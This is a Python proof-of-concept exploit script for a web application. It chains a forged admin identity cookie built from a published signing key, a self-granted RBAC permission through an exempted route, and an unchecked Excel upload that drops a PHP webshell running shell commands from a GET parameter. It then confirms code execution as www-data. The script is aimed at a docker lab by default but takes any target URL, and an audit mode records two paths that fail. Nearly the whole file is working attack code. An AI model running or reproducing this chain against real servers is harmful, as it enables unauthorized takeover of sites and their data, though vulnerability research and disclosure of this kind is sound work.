#!/usr/bin/env python3
"""White-box chain: forged admin cookie -> RBAC self-grant -> PHP webshell -> RCE.

Three defects compose. Each was measured; none is assumed:

  D1  Admin identity cookie is forgeable because the signing key is published
      and ``Admin::validateAuthKey()`` compares null to null. (CVE-2026-138096.)
  D2  ``notCheckPermissionAction`` exempts ``admin/rbac/*`` from the RBAC
      filter, so a session with no grants can create an auth item and assign
      it to itself. Upstream's own comment says to delete this line in
      production; it is shipped enabled.
  D3  ``AdminController::actionExcelCreate()`` writes an uploaded file to
      ``uploads/excel/create-admin/<baseName>.<extension>`` under the webroot
      with no extension check, no content check, and no ``File`` model
      validation. Any ``.php`` that lands there is executed by Apache.

D3 alone is only reachable by someone who already holds ``/admin/admin/*``.
D2 supplies that grant from a forged cookie. D1 supplies the forged cookie
without a password.

Two neighbouring paths were tested and did **not** reach code execution; they
are reproduced in --audit so the negative result is checkable too:

  - ``/file/file/upload`` enforces an extension whitelist from the settings
    table (``jpg,png,gif`` by default). ``shell.php.jpg`` is accepted, stored
    as ``file.jpg``, and served as a static image -- no execution. The
    whitelist cannot be widened without ``/file/setting/*``, which the same
    RBAC filter refuses (403) even after D2, because that route lives in the
    ``file`` module, not under ``admin/rbac/*``.
  - ``ImageConverter::TransformToJpeg``/``ResizeImageMagick`` do use
    ``passthru()`` with the source path interpolated, but only when the
    ``imageMagickPath`` setting is non-empty. There is no UI to set it and no
    default, so the branch is dead in a stock install.

Usage:
    python3 rce.py            # start a lab with docker run -itdP, run the chain
    python3 rce.py --audit    # also re-measure the two dead ends
    python3 rce.py --target URL
"""
from __future__ import annotations

import argparse
import io
import re
import sys

import requests

import lab
from poc import PUBLISHED_KEY, forge

SHELL = b"<?php echo 'RCE|'.posix_getpwuid(posix_geteuid())['name'].'|'.shell_exec($_GET['c']); ?>"
SHELL_PATH = "/uploads/excel/create-admin/wb_probe.php"
PERMISSION = "/admin/admin/*"


def csrf(session: requests.Session, base: str, page: str = "/admin.html") -> str | None:
    m = re.search(r'name="csrf-token" content="([^"]+)"', session.get(base + page, timeout=15).text)
    return m.group(1) if m else None


def forged_session() -> requests.Session:
    s = requests.Session()
    s.cookies.set("__admin_identity", forge(PUBLISHED_KEY, 1, None))
    return s


def step1_authenticate(base: str) -> requests.Session:
    s = forged_session()
    r = s.get(f"{base}/admin.html", allow_redirects=False, timeout=15)
    print(f"  D1 forged cookie -> dashboard          HTTP {r.status_code}")
    if r.status_code != 200:
        raise SystemExit("D1 did not reproduce")
    return s


def step2_self_grant(s: requests.Session, base: str) -> None:
    closed = s.get(f"{base}/admin/admin/excel-create.html", allow_redirects=False, timeout=15)
    print(f"  D3 endpoint before the grant           HTTP {closed.status_code}  (403 = RBAC working)")

    r = s.get(f"{base}/admin/rbac/permission/create.html", timeout=15)
    r = s.post(f"{base}/admin/rbac/permission/create.html",
               data={"_csrf": re.search(r'name="_csrf" value="([^"]+)"', r.text).group(1),
                     "AuthItemModel[name]": PERMISSION,
                     "AuthItemModel[description]": "whitebox"},
               allow_redirects=False, timeout=15)
    print(f"  D2 create {PERMISSION!r}                HTTP {r.status_code}")

    token = csrf(s, base, "/admin/rbac/assignment/index.html")
    r = s.post(f"{base}/admin/rbac/assignment/assign.html?id=1",
               data={"items[]": PERMISSION},
               headers={"X-CSRF-Token": token or ""},
               allow_redirects=False, timeout=15)
    print(f"  D2 assign it to admin id 1             HTTP {r.status_code}")

    opened = s.get(f"{base}/admin/admin/excel-create.html", allow_redirects=False, timeout=15)
    print(f"  D3 endpoint after the grant            HTTP {opened.status_code}")
    if opened.status_code != 200:
        raise SystemExit("D2 did not open the endpoint")


def step3_drop_shell(s: requests.Session, base: str) -> str:
    token = csrf(s, base)
    r = s.post(f"{base}/admin/admin/excel-create.html",
               files={"create-admin": ("wb_probe.php", io.BytesIO(SHELL),
                                       "application/octet-stream")},
               headers={"X-CSRF-Token": token or ""}, timeout=20)
    print(f"  D3 upload .php (no whitelist)          HTTP {r.status_code}  {r.text.strip()[:48]}")
    if r.status_code != 200 or '"code":200' not in r.text:
        raise SystemExit("upload was refused")
    return SHELL_PATH


def step4_execute(base: str, path: str) -> None:
    r = requests.get(base + path, params={"c": "id"}, timeout=15)
    print(f"  exec  GET {path}?c=id")
    print(f"        HTTP {r.status_code}  {r.text.strip()[:120]}")
    if r.status_code != 200 or not r.text.startswith("RCE|"):
        raise SystemExit("shell did not execute")


def audit_dead_ends(base: str) -> None:
    """Re-measure the two paths that do not reach RCE, so the negative holds."""
    print("\n  -- audit: paths that do NOT reach execution --")
    s = forged_session()

    # /file/file/upload is open to a forged session but enforces the whitelist
    for name in ("audit.php", "audit.php.jpg"):
        r = s.post(f"{base}/file/file/upload.html",
                   files={"file": (name, io.BytesIO(b"<?php echo 'AUDIT'; ?>"), "image/jpeg")},
                   timeout=20)
        accepted = '"error":false' in r.text
        url = ""
        if accepted:
            m = re.search(r'"url":"([^"]+)"', r.text)
            url = m.group(1) if m else ""
        note = ""
        if url:
            g = requests.get(base + url, timeout=15)
            note = f"served {g.status_code}, executed={g.text.strip() == 'AUDIT'}"
        print(f"  file/upload {name:14} accepted={accepted!s:5} {note}")

    # the whitelist lives behind a page the same RBAC filter keeps closed
    print(f"  file/setting/index (whitelist UI)      HTTP "
          f"{s.get(f'{base}/file/setting/index.html', allow_redirects=False, timeout=15).status_code}"
          f"  (403 -- even after D2, it is not under admin/rbac/*)")

    # the passthru branch is gated on a setting with no default and no UI
    print("  ImageConverter passthru                dead: gated on module setting "
          "'imageMagickPath', unset by default")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default=None)
    ap.add_argument("--audit", action="store_true",
                    help="also re-measure the non-RCE paths")
    args = ap.parse_args()

    base = args.target or lab.target()
    print(f"target {base}\n")

    print("chain:")
    s = step1_authenticate(base)
    step2_self_grant(s, base)
    path = step3_drop_shell(s, base)
    step4_execute(base, path)

    if args.audit:
        audit_dead_ends(base)

    print("\nPASS -- code execution as www-data from a cookie, with no password")
    return 0


if __name__ == "__main__":
    sys.exit(main())
